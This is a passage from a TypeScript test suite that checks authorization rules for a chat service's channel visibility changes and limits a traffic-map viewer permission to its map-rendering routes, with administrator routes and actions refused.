    })
    const { chatRoutes } = await import('../../../routes/chat.js')
    app = await appWith(chatRoutes, '/chat')
  })
  afterAll(() => app.close())

  it('someone left out may still make private channels, never open or role-wide ones', async () => {
    const open = await make('open')
    expect(open.statusCode).toBe(403)
    expect(open.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    expect((await make('role')).statusCode).toBe(400) // no role named: the old check answers
    const priv = await make('private')
    expect(priv.statusCode, priv.body).toBeLessThan(300)
  })

  it('a holder makes an open channel (every role holds it on day one)', async () => {
    hold(KEY, OTHER)
    const open = await make('open')
    expect(open.statusCode, open.body).toBeLessThan(300)
  })

  it('someone left out cannot open their private channel to everyone', async () => {
    const priv = await make('private')
    expect(priv.statusCode).toBeLessThan(300)
    const row = (await db()('nivaro_chat_channels')
      .where({ created_by: OTHER, visibility: 'private' })
      .orderBy('id', 'desc')
      .first('id')) as { id: number }
    const res = await app.inject({
      method: 'PATCH',
      url: `/chat/channels/${row.id}`,
      payload: { visibility: 'open' }
    })
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
  })

  async function ownChannel(visibility: string, role: string | null = null): Promise<number> {
    const [row] = await db()('nivaro_chat_channels')
      .insert({ key: `own-${++n}`, name: `Own ${n}`, visibility, role, created_by: OTHER })
      .returning('id')
    return Number(typeof row === 'object' ? (row as { id: number }).id : row)
  }
  const patchCh = (id: number, payload: Record<string, unknown>) =>
    app.inject({ method: 'PATCH', url: `/chat/channels/${id}`, payload })

  it('someone left out cannot widen a channel: role → open, or a role channel to another role', async () => {
    const roleCh = await ownChannel('role', 'staff-role')
    for (const payload of [
      { visibility: 'open' },
      { role: 'other-role' },
      { visibility: 'role', role: 'other-role' }
    ]) {
      const res = await patchCh(roleCh, payload)
      expect(res.statusCode, JSON.stringify(payload)).toBe(403)
      expect(res.json()).toMatchObject({ code: 'PERMISSION_REQUIRED' })
    }
    const openCh = await ownChannel('open')
    expect((await patchCh(openCh, { visibility: 'role', role: 'staff-role' })).statusCode).toBe(403)
    const privCh = await ownChannel('private')
    expect((await patchCh(privCh, { visibility: 'role', role: 'staff-role' })).statusCode).toBe(403)
  })

  it('narrowing, or leaving the audience as it is, needs nothing', async () => {
    const roleCh = await ownChannel('role', 'staff-role')
    for (const payload of [{ role: 'STAFF-ROLE' }, { visibility: 'role' }, { name: 'Renamed' }]) {
      const res = await patchCh(roleCh, payload)
      expect(res.statusCode, `${JSON.stringify(payload)} ${res.body}`).toBeLessThan(300)
    }
    const openCh = await ownChannel('open')
    const narrowed = await patchCh(openCh, { visibility: 'private' })
    expect(narrowed.statusCode, narrowed.body).toBeLessThan(300)
  })

  it('a holder may widen their own channel', async () => {
    hold(KEY, OTHER)
    const roleCh = await ownChannel('role', 'staff-role')
    const res = await patchCh(roleCh, { role: 'other-role' })
    expect(res.statusCode, res.body).toBeLessThan(300)
    const opened = await patchCh(roleCh, { visibility: 'open' })
    expect(opened.statusCode, opened.body).toBeLessThan(300)
  })
})

// ─── core.traffic_map.view ───────────────────────────────────────────────────

describe('core.traffic_map.view', () => {
  let app: FastifyInstance
  let holderRoutes: string[] = []
  // Administrator GETs under the same prefix that a holder must never reach.
  const ADMIN_GETS = [
    '/credentials',
    '/security/summary',
    '/security/sessions',
    '/follow',
    '/inspect/item/1',
    '/inspect/search',
    '/debug-windows',
    '/debug-windows/1/traces',
    '/probe',
    '/history/jobs',
    '/history/store',
    '/dead-letters',
    '/people',
    '/entity/items/things',
    '/snapshots',
    '/investigations'
  ]

  beforeAll(async () => {
    const { trafficMapAccess, TRAFFIC_MAP_HOLDER_ROUTES } = await import(
      '../../../routes/traffic-map.js'
    )
    holderRoutes = [...TRAFFIC_MAP_HOLDER_ROUTES]
    app = Fastify()
    await app.register(
      async (tm) => {
        tm.addHook('preHandler', trafficMapAccess())
        for (const r of holderRoutes) tm.get(r, async () => ({ ok: true }))
        for (const r of [
          '/credentials',
          '/security/summary',
          '/security/sessions',
          '/follow',
          '/inspect/:kind/:id',
          '/inspect/search',
          '/debug-windows',
          '/debug-windows/:id/traces',
          '/probe',
          '/history/jobs',
          '/history/store',
          '/dead-letters',
          '/people',
          '/entity/:lane/:entity',
          '/snapshots',
          '/investigations'
        ])
          tm.get(r, async () => ({ ok: true }))
        tm.post('/breakers', async () => ({ ok: true }))
        tm.patch('/map-settings', async () => ({ ok: true }))
      },
      { prefix: '/api/traffic-map' }
    )
    await app.ready()
  })
  afterAll(() => app.close())

  const get = (path: string) => app.inject({ method: 'GET', url: `/api/traffic-map${path}` })

  it('the holder list is only what the map needs to render', () => {
    expect(holderRoutes.sort()).toEqual(
      [
        '/catalog',
        '/cluster-snapshot',
        '/entity-detail',
        '/environment',
        '/map-settings',
        '/node-info',
        '/platform-nodes',
        '/snapshot',
        '/source-detail',
        '/summary',
        '/topology'
      ].sort()
    )
  })

  it('a non-holder is refused reads exactly as before', async () => {
    const res = await get('/snapshot')
    expect(res.statusCode).toBe(403)
    expect(res.json()).toMatchObject({ code: 'ADMIN_ONLY' })
  })

  it('a holder reads every map route and nothing else; every action stays administrator-only', async () => {
    hold('core.traffic_map.view')
    as('holder')
    for (const r of holderRoutes) expect((await get(r)).statusCode, r).toBe(200)
    for (const r of ADMIN_GETS) {
      const res = await get(r)
      expect(res.statusCode, r).toBe(403)
      expect(res.json(), r).toMatchObject({ code: 'ADMIN_ONLY' })
    }
    for (const [method, url] of [
      ['POST', '/api/traffic-map/breakers'],
      ['PATCH', '/api/traffic-map/map-settings']
    ] as const) {
      const act = await app.inject({ method, url, payload: {} })
      expect(act.statusCode, url).toBe(403)
    }
    as('admin')
    for (const r of ADMIN_GETS) expect((await get(r)).statusCode, r).toBe(200)
    expect(
      (await app.inject({ method: 'POST', url: '/api/traffic-map/breakers' })).statusCode
    ).toBe(200)
  })
})
